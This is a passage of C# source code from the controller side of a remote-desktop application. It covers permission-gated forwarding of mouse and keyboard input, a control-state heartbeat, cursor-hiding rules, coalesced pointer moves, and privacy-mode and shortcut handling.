    private void SavePreferredControlMode(ControlMode mode)
    {
        _preferredControlMode = mode;
        try
        {
            var config = _configStore.Load();
            config.LastControlMode = mode;
            _configStore.Save(config);
        }
        catch (Exception ex)
        {
            SetActivityStatus($"Could not save the control-mode preference: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
        }
    }

    private void SavePreferredPrivacyScreen(bool enabled)
    {
        _preferredPrivacyScreenEnabled = enabled;
        try
        {
            var config = _configStore.Load();
            config.LastPrivacyScreenEnabled = enabled;
            _configStore.Save(config);
        }
        catch (Exception ex)
        {
            SetActivityStatus($"Could not save the Privacy Mode preference: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
        }
    }

    private void StartInputHeartbeat()
    {
        _controlHeartbeatFailures = 0;
        if (_inputHeartbeatCts is { IsCancellationRequested: false })
            return;

        var cts = new CancellationTokenSource();
        _inputHeartbeatCts = cts;
        _ = Task.Run(() => InputHeartbeatLoopAsync(cts));
    }

    private void StopInputHeartbeat()
    {
        var cts = _inputHeartbeatCts;
        _inputHeartbeatCts = null;
        try { cts?.Cancel(); } catch { }
        try { cts?.Dispose(); } catch { }
    }

    private async Task InputHeartbeatLoopAsync(CancellationTokenSource cts)
    {
        var token = cts.Token;
        using var timer = new PeriodicTimer(TimeSpan.FromSeconds(4));
        try
        {
            while (await timer.WaitForNextTickAsync(token).ConfigureAwait(false))
            {
                if (_controlModeChanging)
                    continue;
                await SendInputHeartbeatAsync(token).ConfigureAwait(false);
            }
        }
        catch (OperationCanceledException)
        {
        }
        catch (Exception ex)
        {
            if (!token.IsCancellationRequested)
                BeginUi(() => SetActivityStatus($"Control heartbeat stopped: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}"));
        }
    }

    private async Task SendInputHeartbeatAsync(CancellationToken ct = default)
    {
        if ((!_remoteControlActive && !_privacyScreenEnabled) || _activeSessionId is not Guid sid)
            return;
        if (_controlModeChanging || _sessionClient.HubState != HubConnectionState.Connected)
            return;

        try
        {
            var policySeq = _sessionClient.AllocateNextControlPolicySequence();
            await _sessionClient.ReportRemoteControlStateAsync(
                sid,
                controlActive: _remoteControlActive,
                _remoteAudioEnabled,
                _remoteControlActive ? _controlMode : ControlMode.Shared,
                _privacyScreenEnabled,
                ct,
                emergencyShortcut: _shortcutMonitor?.CurrentShortcut,
                policySequence: policySeq);
            Interlocked.Exchange(ref _controlHeartbeatFailures, 0);
        }
        catch (OperationCanceledException) when (ct.IsCancellationRequested)
        {
        }
        catch
        {
            var failures = Interlocked.Increment(ref _controlHeartbeatFailures);
            // A reconnect resets the count and resyncs policy; never stop control while
            // the hub is already recovering.
            if (failures >= 3 && _sessionClient.HubState == HubConnectionState.Connected)
            {
                BeginUi(() =>
                {
                    _autoInputBlocked = true;
                    _shortcutMonitor?.SetExclusiveMode(false);
                    _ = StopRemoteControlAsync(
                        sendReleaseAll: true,
                        "Host control-state lease renewal failed",
                        silent: true);
                });
            }
        }
    }

    private bool IsRemoteCursorVisiblyAvailable(Guid sessionId)
    {
        if (!_hasRenderedWebRtcFrame || _previewFallbackActive)
            return false;

        var nowUtc = DateTime.UtcNow;
        if (_lastRenderedFrameUtc == DateTime.MinValue || nowUtc - _lastRenderedFrameUtc >= TimeSpan.FromSeconds(5))
            return false;

        return _lastHostCursor is { Visible: true } cursor
            && cursor.SessionId == sessionId
            && IsHostPointerLive(cursor);
    }

    private bool ShouldHideLocalCursor(bool insideVideoArea)
    {
        // Preserve the local system cursor by default (like LeoConnect). Never hide it unless
        // remote control is actively driving in Exclusive mode on a remote host AND a live,
        // visible captured host cursor is confirmed available.
        if (!insideVideoArea || _activeSessionId is not Guid sid || !_remoteControlActive || _loopbackSession)
            return false;

        if (_controlMode != ControlMode.Exclusive)
            return false;

        if (!_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return false;

        // Privacy Mode blanks every Host system cursor (including the one composited into
        // the captured desktop), so the Controller must keep its own pointer visible or the
        // operator has nothing to aim with while controlling the Host.
        if (_privacyScreenEnabled)
            return false;

        return IsRemoteCursorVisiblyAvailable(sid);
    }

    private void SyncDetachedOverlayCursorPolicy()
    {
        var allowHide = ShouldHideLocalCursor(insideVideoArea: true);
        _remoteFloatingWindow?.SetAllowHideLocalCursor(allowHide);
        _remoteFullScreenWindow?.SetAllowHideLocalCursor(allowHide);
    }

    private void UpdateControllerCursorFromCurrentPointer()
    {
        if (RemoteVideoImage is null || ViewportBorder is null)
            return;

        var inside = RemoteVideoImage.IsMouseOver
            && MapViewportToNormalized(Mouse.GetPosition(RemoteVideoImage)).IsInsideVideoArea;
        UpdateControllerCursor(default, inside);
    }

    private void HideControllerCursors() => HideRemoteCursor();

    private void UpdateControllerCursor(Point position, bool insideVideoArea)
    {
        _ = position;
        var cursor = ShouldHideLocalCursor(insideVideoArea) ? Cursors.None : Cursors.Arrow;
        if (ViewportBorder is not null)
            ViewportBorder.Cursor = cursor;
        if (RemoteVideoImage is not null)
            RemoteVideoImage.Cursor = cursor;
    }

    private bool IsInteractiveUiControlFocused()
    {
        if (ControlModeComboBox?.IsDropDownOpen == true)
            return true;

        return Keyboard.FocusedElement is System.Windows.Controls.Primitives.TextBoxBase
            or System.Windows.Controls.PasswordBox;
    }

    private void FocusActiveRemoteSurface()
    {
        if (_activeSessionId is null)
            return;
        if (_remoteFullScreenWindow is { IsVisible: true } fullScreen)
            fullScreen.FocusContent();
        else if (_remoteFloatingWindow is { IsVisible: true } floating)
            floating.FocusContent();
        else
            ViewportBorder.Focus();
        _shortcutMonitor?.SetCaptureRemoteKeys(true);
    }

    private void ReleaseViewportMouseCapture()
    {
        if (ViewportBorder is null || !ViewportBorder.IsMouseCaptured)
            return;

        _releasingViewportCapture = true;
        try
        {
            ViewportBorder.ReleaseMouseCapture();
        }
        finally
        {
            _releasingViewportCapture = false;
        }
    }

    private void ViewportBorder_LostMouseCapture(object sender, System.Windows.Input.MouseEventArgs e)
    {
        if (_releasingViewportCapture)
            return;

        if (_remoteControlActive && _activePressedMouseButtons.Count > 0 && _activeSessionId is Guid sid)
        {
            _activePressedMouseButtons.Clear();
            _ = DispatchInputSafeAsync(new RemoteInputEventDto(
                sid,
                0,
                RemoteInputEventKind.ReleaseAll,
                SentAtUtc: DateTimeOffset.UtcNow));
        }
    }

    private void ViewportBorder_GotKeyboardFocus(object sender, KeyboardFocusChangedEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_GotKeyboardFocusCoreAsync(sender, e), "ViewportBorder_GotKeyboardFocus");

    private async Task ViewportBorder_GotKeyboardFocusCoreAsync(object sender, KeyboardFocusChangedEventArgs e)
    {
        if (_activeSessionId is null)
            return;
        await EnsureAutoRemoteInputActiveAsync();
        _shortcutMonitor?.SetCaptureRemoteKeys(true);
    }

    private void ViewportBorder_LostKeyboardFocus(object sender, KeyboardFocusChangedEventArgs e)
    {
        _shortcutMonitor?.SetCaptureRemoteKeys(false);
        // Any keyboard focus that leaves the remote surface releases every held Host key/button.
        // Re-entering the video starts input again automatically. Focus hand-off to a detached
        // viewer is a move between remote surfaces, not a loss.
        if (HasDetachedRemoteViewer())
            return;

        ReleaseViewportMouseCapture();
        _autoInputBlocked = false;
        if (_controlMode != ControlMode.Exclusive)
            _ = StopRemoteControlAsync(
                sendReleaseAll: true,
                "Remote surface lost keyboard focus",
                silent: true);
    }

    private void ViewportBorder_MouseMove(object sender, System.Windows.Input.MouseEventArgs e)
    {
        if (_injectedInput.IsInjectedMouse() || HasDetachedRemoteViewer())
            return;

        var pos = e.GetPosition(RemoteVideoImage);
        var mapped = MapViewportToNormalized(pos);
        var dragging = ViewportBorder.IsMouseCaptured;
        UpdateControllerCursor(pos, mapped.IsInsideVideoArea);

        if ((mapped.IsInsideVideoArea || dragging)
            && IsActive
            && !ViewportBorder.IsKeyboardFocusWithin
            && !IsInteractiveUiControlFocused())
        {
            ViewportBorder.Focus();
        }

        SetRemoteVideoPointerInside(mapped.IsInsideVideoArea || dragging);
        if (!_remoteControlActive || _activeSessionId is not Guid sid || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        if (!mapped.IsInsideVideoArea && !dragging)
            return;

        // Coalesce moves: always keep the latest pointer position and never let a slow hub round trip
        // build a backlog. At most a few sends are in flight; intermediate positions are dropped.
        QueueCoalescedMove(sid, mapped.NormalizedX, mapped.NormalizedY);
    }

    private void QueueCoalescedMove(Guid sid, double normalizedX, double normalizedY)
    {
        _pendingMoveX = normalizedX;
        _pendingMoveY = normalizedY;
        Interlocked.Increment(ref _pendingMoveSeq);

        var now = Environment.TickCount64;
        var elapsed = now - _lastMouseMoveSentTicks;
        if (elapsed >= 16)
        {
            _moveFlushTimer?.Stop();
            _lastMouseMoveSentTicks = now;
            TrySendCoalescedMove(sid);
            return;
        }

        if (_moveFlushTimer is null)
        {
            _moveFlushTimer = new DispatcherTimer(DispatcherPriority.Input, Dispatcher)
            {
                Interval = TimeSpan.FromMilliseconds(16)
            };
            _moveFlushTimer.Tick += (_, _) =>
            {
                _moveFlushTimer?.Stop();
                if (_remoteControlActive && _activeSessionId is Guid activeSid)
                {
                    _lastMouseMoveSentTicks = Environment.TickCount64;
                    TrySendCoalescedMove(activeSid);
                }
            };
        }

        if (!_moveFlushTimer.IsEnabled)
        {
            _moveFlushTimer.Interval = TimeSpan.FromMilliseconds(Math.Max(1, 16 - elapsed));
            _moveFlushTimer.Start();
        }
    }

    private void TrySendCoalescedMove(Guid sid)
    {
        if (!_remoteControlActive || _activeSessionId != sid)
            return;
        if (!_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        var seq = Interlocked.Read(ref _pendingMoveSeq);
        if (seq == 0 || seq == Interlocked.Read(ref _lastMoveSentSeq))
            return;
        if (Volatile.Read(ref _movesInFlight) >= 4)
            return;

        Interlocked.Exchange(ref _lastMoveSentSeq, seq);
        Interlocked.Increment(ref _movesInFlight);
        var x = _pendingMoveX;
        var y = _pendingMoveY;
        _ = SendCoalescedMoveAsync(sid, x, y);
    }

    private async Task SendCoalescedMoveAsync(Guid sid, double x, double y)
    {
        try
        {
            if (_remoteControlActive && _activeSessionId == sid)
            {
                await _sessionClient.SendRemoteInputAsync(new RemoteInputEventDto(
                    sid,
                    0,
                    RemoteInputEventKind.MouseMoveAbsolute,
                    NormalizedX: x,
                    NormalizedY: y,
                    Modifiers: ReadCurrentModifiers(),
                    SentAtUtc: DateTimeOffset.UtcNow));
            }
        }
        catch (Exception ex)
        {
            // A revoked permission / ended session surfaces only on the next invocation. Stop remote
            // control so the UI reflects reality instead of silently swallowing the error forever.
            var message = ex.Message;
            if (message.Contains("denied", StringComparison.OrdinalIgnoreCase)
                || message.Contains("revoked", StringComparison.OrdinalIgnoreCase)
                || message.Contains("not joined", StringComparison.OrdinalIgnoreCase)
                || message.Contains("not active", StringComparison.OrdinalIgnoreCase)
                || message.Contains("ended", StringComparison.OrdinalIgnoreCase))
            {
                _autoInputBlocked = true;
                await StopRemoteControlAsync(
                    sendReleaseAll: false,
                    AuditSecretRedactor.Sanitize(message),
                    silent: true);
            }
        }
        finally
        {
            Interlocked.Decrement(ref _movesInFlight);
        }

        // If the pointer settled while a send was in flight, flush the final position.
        TrySendCoalescedMove(sid);
    }

    private static bool IsWpfMouseButtonPressed(MouseButton button) =>
        button switch
        {
            MouseButton.Left => Mouse.LeftButton == MouseButtonState.Pressed,
            MouseButton.Right => Mouse.RightButton == MouseButtonState.Pressed,
            MouseButton.Middle => Mouse.MiddleButton == MouseButtonState.Pressed,
            MouseButton.XButton1 => Mouse.XButton1 == MouseButtonState.Pressed,
            MouseButton.XButton2 => Mouse.XButton2 == MouseButtonState.Pressed,
            _ => false
        };

    private void ViewportBorder_MouseDown(object sender, MouseButtonEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_MouseDownCoreAsync(sender, e), "ViewportBorder_MouseDown");

    private async Task ViewportBorder_MouseDownCoreAsync(object sender, MouseButtonEventArgs e)
    {
        if (_injectedInput.IsInjectedMouse())
            return;

        var mapped = MapViewportToNormalized(e.GetPosition(RemoteVideoImage));
        if (!mapped.IsInsideVideoArea)
            return;

        var btn = MapWpfMouseButton(e.ChangedButton);
        if (btn == RemoteMouseButton.None)
            return;

        var modifiers = ReadCurrentModifiers();
        ViewportBorder.Focus();
        e.Handled = true;

        if (!_remoteControlActive)
        {
            if (e.ButtonState == MouseButtonState.Pressed)
                ViewportBorder.CaptureMouse();

            _autoInputPointerInside = true;
            _autoInputBlocked = false;
            await EnsureAutoRemoteInputActiveAsync();

            if (!_remoteControlActive
                || _activeSessionId is not Guid activatedSid
                || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            {
                ReleaseViewportMouseCapture();
                return;
            }

            if (!IsWpfMouseButtonPressed(e.ChangedButton))
            {
                ReleaseViewportMouseCapture();
                await DispatchInputSafeAsync(new RemoteInputEventDto(
                    activatedSid,
                    0,
                    RemoteInputEventKind.MouseButtonDown,
                    NormalizedX: mapped.NormalizedX,
                    NormalizedY: mapped.NormalizedY,
                    MouseButton: btn,
                    Modifiers: modifiers,
                    SentAtUtc: DateTimeOffset.UtcNow));
                await DispatchInputSafeAsync(new RemoteInputEventDto(
                    activatedSid,
                    0,
                    RemoteInputEventKind.MouseButtonUp,
                    NormalizedX: mapped.NormalizedX,
                    NormalizedY: mapped.NormalizedY,
                    MouseButton: btn,
                    Modifiers: modifiers,
                    SentAtUtc: DateTimeOffset.UtcNow));
                return;
            }

            _activePressedMouseButtons.Add(btn);
            await DispatchInputSafeAsync(new RemoteInputEventDto(
                activatedSid,
                0,
                RemoteInputEventKind.MouseButtonDown,
                NormalizedX: mapped.NormalizedX,
                NormalizedY: mapped.NormalizedY,
                MouseButton: btn,
                Modifiers: modifiers,
                SentAtUtc: DateTimeOffset.UtcNow));
            return;
        }

        if (_activeSessionId is not Guid sid || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        if (e.ButtonState == MouseButtonState.Pressed)
            ViewportBorder.CaptureMouse();
        _activePressedMouseButtons.Add(btn);
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.MouseButtonDown,
            NormalizedX: mapped.NormalizedX,
            NormalizedY: mapped.NormalizedY,
            MouseButton: btn,
            Modifiers: modifiers,
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private void ViewportBorder_MouseUp(object sender, MouseButtonEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_MouseUpCoreAsync(sender, e), "ViewportBorder_MouseUp");

    private async Task ViewportBorder_MouseUpCoreAsync(object sender, MouseButtonEventArgs e)
    {
        if (_injectedInput.IsInjectedMouse())
            return;

        ReleaseViewportMouseCapture();

        var btn = MapWpfMouseButton(e.ChangedButton);
        if (btn == RemoteMouseButton.None)
            return;

        _activePressedMouseButtons.Remove(btn);
        if (!_remoteControlActive || _activeSessionId is not Guid sid || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        var mapped = MapViewportToNormalized(e.GetPosition(RemoteVideoImage));
        e.Handled = true;
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.MouseButtonUp,
            NormalizedX: mapped.NormalizedX,
            NormalizedY: mapped.NormalizedY,
            MouseButton: btn,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private void ViewportBorder_MouseWheel(object sender, MouseWheelEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_MouseWheelCoreAsync(sender, e), "ViewportBorder_MouseWheel");

    private async Task ViewportBorder_MouseWheelCoreAsync(object sender, MouseWheelEventArgs e)
    {
        if (_injectedInput.IsInjectedMouse())
            return;
        if (!_remoteControlActive || _activeSessionId is not Guid sid || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        if (!MapViewportToNormalized(e.GetPosition(RemoteVideoImage)).IsInsideVideoArea)
            return;

        e.Handled = true;
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.MouseWheel,
            WheelDelta: e.Delta,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private void ViewportBorder_PreviewKeyDown(object sender, System.Windows.Input.KeyEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_PreviewKeyDownCoreAsync(sender, e), "ViewportBorder_PreviewKeyDown");

    private async Task ViewportBorder_PreviewKeyDownCoreAsync(object sender, System.Windows.Input.KeyEventArgs e)
    {
        if (_injectedInput.IsInjectedKeyboard())
            return;

        if (MatchesShortcut(e, _privacyModeShortcut) && _activeSessionId is not null)
        {
            e.Handled = true;
            await ApplyPrivacyAsync(!_privacyScreenEnabled);
            return;
        }

        if (MatchesShortcut(e, _audioToggleShortcut) && _activeSessionId is not null)
        {
            e.Handled = true;
            await ToggleRemoteAudioAsync();
            return;
        }

        if (MatchesShortcut(e, _microphoneToggleShortcut) && _activeSessionId is not null)
        {
            e.Handled = true;
            await ToggleRemoteMicrophoneAsync();
            return;
        }

        if (MatchesShortcut(e, _cameraToggleShortcut) && _activeSessionId is not null)
        {
            e.Handled = true;
            await ToggleRemoteCameraAsync();
            return;
        }

        var keyboardSessionId = _activeSessionId ?? Guid.Empty;
        if (keyboardSessionId != Guid.Empty
            && !_remoteControlActive
            && _controlMode != ControlMode.ViewOnly
            && (_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlKeyboard)
                || _sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse)))
        {
            // A deliberate keypress over the remote surface recovers a transiently blocked
            // auto-input state instead of requiring a disconnect/reconnect.
            _autoInputBlocked = false;
            _autoInputPointerInside = true;
            await EnsureAutoRemoteInputActiveAsync();
        }

        if (!_remoteControlActive || keyboardSessionId == Guid.Empty || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlKeyboard))
            return;
        var sid = keyboardSessionId;

        var actualKey = ResolveActualKey(e);
        var vk = (ushort)Math.Clamp(KeyInterop.VirtualKeyFromKey(actualKey), 0, 0xFE);
        if (vk == 0)
            return;

        e.Handled = true;
        if (TryGetPrintableText(actualKey, out var text))
        {
            _textInputKeys.Add(vk);
            await DispatchInputSafeAsync(new RemoteInputEventDto(
                sid,
                0,
                RemoteInputEventKind.KeyDown,
                VirtualKeyCode: vk,
                Modifiers: ReadCurrentModifiers(),
                SentAtUtc: DateTimeOffset.UtcNow,
                Text: text));
            return;
        }

        _textInputKeys.Remove(vk);
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.KeyDown,
            VirtualKeyCode: vk,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private void ViewportBorder_PreviewKeyUp(object sender, System.Windows.Input.KeyEventArgs e)
        => _ = RunUiActionAsync(() => ViewportBorder_PreviewKeyUpCoreAsync(sender, e), "ViewportBorder_PreviewKeyUp");

    private async Task ViewportBorder_PreviewKeyUpCoreAsync(object sender, System.Windows.Input.KeyEventArgs e)
    {
        if (_injectedInput.IsInjectedKeyboard())
            return;
        if (!_remoteControlActive || _activeSessionId is not Guid sid || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlKeyboard))
            return;

        var actualKey = ResolveActualKey(e);
        var vk = (ushort)Math.Clamp(KeyInterop.VirtualKeyFromKey(actualKey), 0, 0xFE);
        if (vk == 0)
            return;

        e.Handled = true;
        if (_textInputKeys.Remove(vk))
            return;
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.KeyUp,
            VirtualKeyCode: vk,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private static bool MatchesShortcut(System.Windows.Input.KeyEventArgs e, string shortcut)
    {
        var actualKey = ResolveActualKey(e);
        var virtualKey = KeyInterop.VirtualKeyFromKey(actualKey);
        var modifiers = Keyboard.Modifiers;
        return ControlShortcutParser.Matches(
            shortcut,
            virtualKey,
            modifiers.HasFlag(ModifierKeys.Alt),
            modifiers.HasFlag(ModifierKeys.Control),
            modifiers.HasFlag(ModifierKeys.Shift));
    }

    /// <summary>
    /// Resolves the Controller's produced character instead of forwarding only the virtual key.
    /// The Host may have a different keyboard layout or Caps Lock state, so printable input is
    /// injected as Unicode while shortcuts and navigation keys keep the virtual-key path.
    /// </summary>
    private static bool TryGetPrintableText(Key key, out string text)
    {
        text = string.Empty;
        var modifiers = Keyboard.Modifiers;
        // AltGr is Ctrl+Alt on Windows. Preserve it so layout-specific symbols still use
        // ToUnicodeEx instead of being mistaken for a shortcut.
        var altGr = modifiers.HasFlag(ModifierKeys.Control)
            && modifiers.HasFlag(ModifierKeys.Alt)
            && Keyboard.IsKeyDown(Key.RightAlt);
        if ((modifiers & ModifierKeys.Windows) != 0)
            return false;
        if (!altGr && (modifiers & (ModifierKeys.Control | ModifierKeys.Alt)) != 0)
            return false;

        var vk = (uint)KeyInterop.VirtualKeyFromKey(key);
        if (vk is 0 or 0x10 or 0x11 or 0x12 or 0x14 or 0x5B or 0x5C)
            return false;

        var state = new byte[256];
        if (!GetKeyboardState(state))
            return false;

        state[0x14] = (byte)(Keyboard.IsKeyToggled(Key.CapsLock) ? 1 : 0);
        state[0x10] = (byte)((Keyboard.IsKeyDown(Key.LeftShift) || Keyboard.IsKeyDown(Key.RightShift)) ? 0x80 : 0);
        state[0x11] = (byte)((Keyboard.IsKeyDown(Key.LeftCtrl) || Keyboard.IsKeyDown(Key.RightCtrl)) ? 0x80 : 0);
        state[0x12] = (byte)((Keyboard.IsKeyDown(Key.LeftAlt) || Keyboard.IsKeyDown(Key.RightAlt)) ? 0x80 : 0);
        state[0xA5] = (byte)(Keyboard.IsKeyDown(Key.RightAlt) ? 0x80 : 0);

        var scan = MapVirtualKey(vk, 0);
        var builder = new StringBuilder(8);
        var count = ToUnicodeEx(vk, scan, state, builder, builder.Capacity, 0, GetKeyboardLayout(0));
        if (count <= 0)
            return false;

        text = builder.ToString(0, count);
        return text.Length > 0 && !text.Any(char.IsControl);
    }

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] keyState);

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int ToUnicodeEx(
        uint virtualKey,
        uint scanCode,
        byte[] keyState,
        [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder character,
        int characterCount,
        uint flags,
        IntPtr keyboardLayout);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint code, uint mapType);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint threadId);

    private static Key ResolveActualKey(System.Windows.Input.KeyEventArgs e) =>
        e.Key switch
        {
            Key.System => e.SystemKey,
            Key.ImeProcessed => e.ImeProcessedKey,
            Key.DeadCharProcessed => e.DeadCharProcessedKey,
            _ => e.Key
        };

    private ViewportPointMappingResult MapViewportToNormalized(Point pos)
    {
        var mon = new MonitorInfo(0, "REMOTE", 0, 0, Math.Max(1, _remoteVideoWidth), Math.Max(1, _remoteVideoHeight), true, 0);
        return DesktopCoordinateMapper.MapViewportPoint(
            pos.X,
            pos.Y,
            Math.Max(1, RemoteVideoImage.ActualWidth),
            Math.Max(1, RemoteVideoImage.ActualHeight),
            _remoteVideoWidth,
            _remoteVideoHeight,
            mon);
    }

    private void WireRemoteOverlayInput(RemoteOverlayWindow overlay)
    {
        overlay.PointerMoved += SendOverlayPointerMove;
        overlay.PointerInsideVideoChanged += inside =>
        {
            if (isActiveOverride(overlay))
                SetRemoteVideoPointerInside(inside);
        };
        overlay.MouseButtonChanged += (point, size, button, down) => _ = SendOverlayMouseButtonAsync(point, size, button, down);
        overlay.WheelChanged += delta => _ = SendOverlayWheelAsync(delta);
        overlay.KeyChanged += (key, down) => _ = SendOverlayKeyAsync(key, down);

        // The detached/full-screen viewer is a separate window. Arm the Win/Alt+Tab
        // capture only while it is the active Leo Access surface, otherwise Win+L would
        // lock the Controller PC instead of the Host.
        overlay.Activated += async (_, _) =>
        {
            if (!isActiveOverride(overlay) || _activeSessionId is null)
                return;
            await EnsureAutoRemoteInputActiveAsync();
            _shortcutMonitor?.SetCaptureRemoteKeys(true);
        };
        overlay.Deactivated += (_, _) =>
        {
            if (isActiveOverride(overlay))
                _shortcutMonitor?.SetCaptureRemoteKeys(false);
        };
        overlay.Closed += (_, _) =>
        {
            if (isActiveOverride(overlay))
                _shortcutMonitor?.SetCaptureRemoteKeys(false);
        };
        overlay.ToggleModeRequested += () =>
        {
            _ = ToggleControlModeAsync(fromShortcut: true);
            overlay.FocusContent();
        };
        overlay.PrivacyToggleRequested += () => _ = ApplyPrivacyAsync(!_privacyScreenEnabled);
        overlay.AudioToggleRequested += () => _ = ToggleRemoteAudioAsync();
        overlay.MicrophoneToggleRequested += () => _ = ToggleRemoteMicrophoneAsync();
        overlay.CameraToggleRequested += () => _ = ToggleRemoteCameraAsync();
        overlay.InputReleaseRequested += () =>
        {
            if (isActiveOverride(overlay))
                SetRemoteVideoPointerInside(false);
        };

        overlay.SetControlMode(_controlMode, _privacyScreenEnabled);
        overlay.SetSessionState(
            _activeSessionId is not null
                && (_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse)
                    || _sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlKeyboard)),
            _activeSessionId is not null);

        bool isActiveOverride(RemoteOverlayWindow candidate) =>
            ReferenceEquals(candidate, _remoteFullScreenWindow)
            || ReferenceEquals(candidate, _remoteFloatingWindow);
    }

    private ViewportPointMappingResult MapOverlayPoint(Point point, Size size)
    {
        var mon = new MonitorInfo(0, "REMOTE", 0, 0, Math.Max(1, _remoteVideoWidth), Math.Max(1, _remoteVideoHeight), true, 0);
        return DesktopCoordinateMapper.MapViewportPoint(
            point.X,
            point.Y,
            Math.Max(1, size.Width),
            Math.Max(1, size.Height),
            _remoteVideoWidth,
            _remoteVideoHeight,
            mon);
    }

    private void SendOverlayPointerMove(Point point, Size size)
    {
        if (_injectedInput.IsInjectedMouse())
            return;
        if (!_remoteControlActive || _activeSessionId is not Guid sid
            || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;
        var mapped = MapOverlayPoint(point, size);
        if (!mapped.IsInsideVideoArea)
            return;
        QueueCoalescedMove(sid, mapped.NormalizedX, mapped.NormalizedY);
    }

    private async Task SendOverlayMouseButtonAsync(Point point, Size size, MouseButton button, bool down)
    {
        if (_injectedInput.IsInjectedMouse())
            return;

        var mapped = MapOverlayPoint(point, size);
        var btn = MapWpfMouseButton(button);
        if (btn == RemoteMouseButton.None || (down && !mapped.IsInsideVideoArea))
            return;

        var modifiers = ReadCurrentModifiers();
        if (!_remoteControlActive && down)
        {
            _autoInputPointerInside = true;
            _autoInputBlocked = false;
            await EnsureAutoRemoteInputActiveAsync();

            if (_remoteControlActive && _activeSessionId is Guid activatedSid
                && _sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse)
                && !IsWpfMouseButtonPressed(button))
            {
                await DispatchInputSafeAsync(new RemoteInputEventDto(
                    activatedSid,
                    0,
                    RemoteInputEventKind.MouseButtonDown,
                    NormalizedX: mapped.NormalizedX,
                    NormalizedY: mapped.NormalizedY,
                    MouseButton: btn,
                    Modifiers: modifiers,
                    SentAtUtc: DateTimeOffset.UtcNow));
                await DispatchInputSafeAsync(new RemoteInputEventDto(
                    activatedSid,
                    0,
                    RemoteInputEventKind.MouseButtonUp,
                    NormalizedX: mapped.NormalizedX,
                    NormalizedY: mapped.NormalizedY,
                    MouseButton: btn,
                    Modifiers: modifiers,
                    SentAtUtc: DateTimeOffset.UtcNow));
                return;
            }
        }

        if (!_remoteControlActive || _activeSessionId is not Guid sid
            || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;

        if (down)
            _activePressedMouseButtons.Add(btn);
        else
            _activePressedMouseButtons.Remove(btn);

        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            down ? RemoteInputEventKind.MouseButtonDown : RemoteInputEventKind.MouseButtonUp,
            NormalizedX: mapped.NormalizedX,
            NormalizedY: mapped.NormalizedY,
            MouseButton: btn,
            Modifiers: modifiers,
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private async Task SendOverlayWheelAsync(int delta)
    {
        if (_injectedInput.IsInjectedMouse())
            return;
        if (!_remoteControlActive || _activeSessionId is not Guid sid
            || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlMouse))
            return;
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            RemoteInputEventKind.MouseWheel,
            WheelDelta: delta,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private async Task SendOverlayKeyAsync(Key key, bool down)
    {
        if (_injectedInput.IsInjectedKeyboard())
            return;
        if (!_remoteControlActive && _activeSessionId is not null)
            await EnsureAutoRemoteInputActiveAsync();
        if (!_remoteControlActive || _activeSessionId is not Guid sid
            || !_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.ControlKeyboard))
            return;
        var vk = (ushort)Math.Clamp(KeyInterop.VirtualKeyFromKey(key), 0, 0xFE);
        if (vk == 0)
            return;
        if (down && TryGetPrintableText(key, out var text))
        {
            _textInputKeys.Add(vk);
            await DispatchInputSafeAsync(new RemoteInputEventDto(
                sid,
                0,
                RemoteInputEventKind.KeyDown,
                VirtualKeyCode: vk,
                Modifiers: ReadCurrentModifiers(),
                SentAtUtc: DateTimeOffset.UtcNow,
